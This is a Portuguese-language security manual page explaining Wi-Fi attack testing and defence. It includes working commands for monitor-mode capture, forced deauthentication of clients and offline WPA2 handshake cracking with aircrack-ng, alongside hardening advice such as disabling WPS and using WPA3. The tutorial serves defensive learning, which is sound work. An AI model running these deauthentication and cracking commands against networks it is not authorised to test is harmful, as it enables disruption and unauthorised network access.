# Wi-Fi: por que a sua rede aguenta (ou não)

[← Manual](../00-indice.md) · Guia: [Red Team](../../guias/19-red-team.md)

> [!NOTE]
> Esta página explica **o que** um teste de Wi-Fi demonstra, traz um laboratório para você reproduzir a
> captura e a quebra **na sua própria rede** (ou em rádios virtuais, sem hardware), e mostra como fechar
> cada brecha. O ataque só serve para você ver onde a sua rede falha e corrigir.

> [!WARNING]
> Capturar ou injetar tráfego numa rede sem fio que não é sua é crime, mesmo "só para testar". Um teste de
> Wi-Fi de verdade tem autorização por escrito, inclusive do dono do prédio.

## O que um teste de Wi-Fi procura

Três coisas, nesta ordem: uma senha fraca, o WPS (o atalho de conexão por botão ou PIN) ligado e a
falta de proteção dos quadros de gerenciamento. As
ferramentas abaixo só mostram se elas existem; a correção é sempre no roteador.

## Aircrack-ng

**O que demonstra:** o WPA2 com senha (PSK) deixa o aparelho **adivinhar a senha offline**. Basta capturar
o momento em que um aparelho entra na rede (*handshake*) e testar uma lista de senhas no próprio PC, sem
mais contato com a rede. Senha curta ou comum cai em minutos.

**Depende de:** estar no alcance da rede e capturar um handshake; só funciona contra WPA/WPA2-PSK.

| Como perceber | Como corrigir |
|---|---|
| não dá para "perceber" a quebra: ela acontece offline, longe de você | senha longa e aleatória (20+ caracteres): cada caractere a mais multiplica o custo |
| redes que ainda usam WPA ou WPA2 sozinho | WPA3, ou ao menos WPA2 com senha longa |

Documentação: [aircrack-ng.org](https://www.aircrack-ng.org/).

## hcxdumptool

**O que demonstra:** nem é preciso esperar alguém entrar na rede. Muitos roteadores entregam, sozinhos, um
valor (PMKID) que serve para o mesmo teste offline da senha. Um pedido só, e a captura começa.

**Depende de:** um roteador que responda ao PMKID; os mais novos, com WPA3, não respondem.

| Como perceber | Como corrigir |
|---|---|
| roteador antigo que entrega o PMKID | atualizar o firmware; ligar o WPA3 |
| senha de rede curta | trocar por uma longa, que resiste mesmo com o PMKID vazado |

Documentação: [repositório oficial](https://github.com/ZerBea/hcxdumptool).

## Wifite2

**O que demonstra:** junta as ferramentas acima num só painel e tenta tudo em sequência: PMKID, handshake e
o ataque ao WPS. Serve para medir, num teste autorizado, quanto tempo a sua rede resiste sem ninguém mexer.

**Depende de:** as mesmas brechas das outras; ele só automatiza.

| Como perceber | Como corrigir |
|---|---|
| o WPS aceita PIN de 8 dígitos, testável em horas | **desligar o WPS** no roteador: é a correção que mais rende |
| a rede cai sozinha e volta (desautenticação, para forçar o handshake) | PMF (abaixo), que protege esses quadros |

Documentação: [repositório oficial](https://github.com/kimocoder/wifite2).

## Receita: capturar e quebrar um handshake (no seu laboratório)

**Situação:** a sua rede WPA2 com senha fraca aguentaria o teste? Reproduza a captura e a quebra — só na
**sua** rede, ou em rádios virtuais.

### Com o seu adaptador Wi-Fi

Precisa de uma placa que entre em **modo monitor** (muitos dongles USB servem; a interna às vezes não). Tenha
um ponto de acesso de teste **seu**, com senha fraca conhecida, e um aparelho seu conectado.

```sh
sudo airmon-ng start wlan0                 # cria wlan0mon (modo monitor)
sudo airodump-ng wlan0mon                  # ache o BSSID e o canal da SUA rede de teste
sudo airodump-ng -c 1 --bssid AA:BB:CC:DD:EE:FF -w captura wlan0mon   # espere "WPA handshake" no topo
```

O *handshake* aparece quando um aparelho entra na rede. Ligue o Wi-Fi de um aparelho **seu**, ou force-o a
reconectar (só os seus): `sudo aireplay-ng --deauth 1 -a AA:BB:CC:DD:EE:FF -c SEU:APARELHO wlan0mon`. Depois:

```sh
aircrack-ng -w lista.txt -b AA:BB:CC:DD:EE:FF captura-01.cap
```

**Confira:** com a senha fraca na lista, sai `KEY FOUND! [ ... ]`; troque a rede para uma senha longa e a
mesma lista termina em `Passphrase not in dictionary`. Pare o monitor: `sudo airmon-ng stop wlan0mon`. A
`lista.txt` é uma wordlist — pequena no laboratório, a `rockyou` num teste real (veja
[Senhas e wordlists](08-senhas-e-wordlists.md#seclists)).

### Sem hardware: rádios virtuais

> [!WARNING]
> O `mac80211_hwsim` cria placas Wi-Fi por software, mas é um **módulo do kernel**. Faça numa VM ou máquina
> descartável, isole as placas num *namespace* de rede, e **descarregue o módulo assim que terminar** — não o
> deixe ligado. Confira com `lsmod | grep mac80211_hwsim` (vazio = desligado).

```sh
sudo modprobe mac80211_hwsim radios=3       # wlan0 (AP), wlan1 (cliente), wlan2 (monitor)
sudo ip netns add wl                        # um namespace só para o laboratório
for i in wlan0 wlan1 wlan2; do
  sudo iw phy "$(cat /sys/class/net/$i/phy80211/name)" set netns name wl
done
R(){ sudo ip netns exec wl "$@"; }          # tudo roda dentro do namespace
R ip link set wlan0 up; R ip link set wlan1 up
cat > ap.conf <<C
interface=wlan0
driver=nl80211
ssid=LabWifi
hw_mode=g
channel=1
wpa=2
wpa_key_mgmt=WPA-PSK
rsn_pairwise=CCMP
wpa_passphrase=verao2024
C
R hostapd -B ap.conf
BSSID=$(R cat /sys/class/net/wlan0/address)
R ip link set wlan2 down; R iw dev wlan2 set type monitor; R ip link set wlan2 up; R iw dev wlan2 set channel 1
R sh -c "airodump-ng --bssid $BSSID -c 1 -w captura wlan2 &"
printf 'network={\n  ssid="LabWifi"\n  psk="verao2024"\n}\n' > cli.conf
R wpa_supplicant -B -i wlan1 -c cli.conf     # o cliente conecta e gera o handshake
sleep 8
printf 'abc123\n123456\nverao2024\n' > lista.txt
R aircrack-ng -w lista.txt -b "$BSSID" captura-01.cap    # KEY FOUND! [ verao2024 ]
```

**Confira:** sai `KEY FOUND! [ verao2024 ]`; uma lista sem essa senha termina em `not in dictionary`. **Desmonte:**

```sh
sudo ip netns del wl
sudo modprobe -r mac80211_hwsim             # descarrega o módulo
lsmod | grep mac80211_hwsim                 # tem de vir vazio
```

## A defesa, em ordem de retorno

| Medida | Por quê |
|---|---|
| **Desligar o WPS** | é a brecha mais fácil e não serve para quase nada |
| **Senha longa e aleatória** | é o que decide o ataque offline; 20+ caracteres |
| **WPA3**, ou WPA2-AES (nunca o TKIP, cifra antiga e fraca) | fecha o PMKID e dificulta o resto |
| **PMF** (*Protected Management Frames*, 802.11w) | impede derrubar aparelhos para forçar o handshake |
| **Rede de visitantes** separada | uma senha vazada não dá acesso à sua rede principal |

## Receita de defesa: revisar o seu roteador

**Situação:** você quer saber se a sua rede de casa aguentaria o teste acima.

**Faça** a lista de antes, abrindo o painel do roteador (em geral `192.168.0.1` ou `192.168.1.1`):

- [ ] Segurança: é **WPA3** ou **WPA2-AES**? (Se disser "WPA/WPA2 misto" ou "TKIP", troque.)
- [ ] WPS: está **desligado**?
- [ ] Senha: tem **20 caracteres ou mais**, sem palavra do dicionário?
- [ ] PMF (ou "802.11w"): está em **obrigatório** ou **opcional**?
- [ ] Há uma **rede de visitantes** separada para aparelhos de outros e para a casa inteligente?

**Confira:** mude o que falhou, uma coisa por vez, e reconecte um aparelho a cada mudança. Se algo parar de
conectar, foi o PMF obrigatório com um aparelho velho: deixe em "opcional".

**Explique:** um aparelho antigo que só fala WPA2 obriga a rede inteira a aceitar WPA2. Por isso a rede de
visitantes vale a pena: ponha o que é velho nela e deixe a principal em WPA3.

## Erros comuns

| Ideia errada | Por quê |
|---|---|
| "esconder o nome da rede protege" | o nome aparece assim que um aparelho se conecta; só atrapalha você |
| "filtrar por endereço físico (MAC) resolve" | o endereço é fácil de copiar; serve de conveniência, não de defesa |
| "ninguém vai estar perto de casa" | o alcance com antena passa de centenas de metros |

## Pratique

- [ ] Faça a lista acima no seu roteador e anote o antes e o depois
- [ ] Descubra se algum aparelho seu ainda exige WPA2 e decida onde ele fica
- [ ] Veja se o WPS está ligado e desligue-o
- [ ] Troque a senha do Wi-Fi por uma frase longa e aleatória
- [ ] Monte o laboratório (adaptador ou rádios virtuais), quebre uma senha fraca sua e repita com uma longa

---

[← Proxy e pacotes](06-proxy-e-pacotes.md) · [Manual](../00-indice.md) · [Senhas e wordlists →](08-senhas-e-wordlists.md)
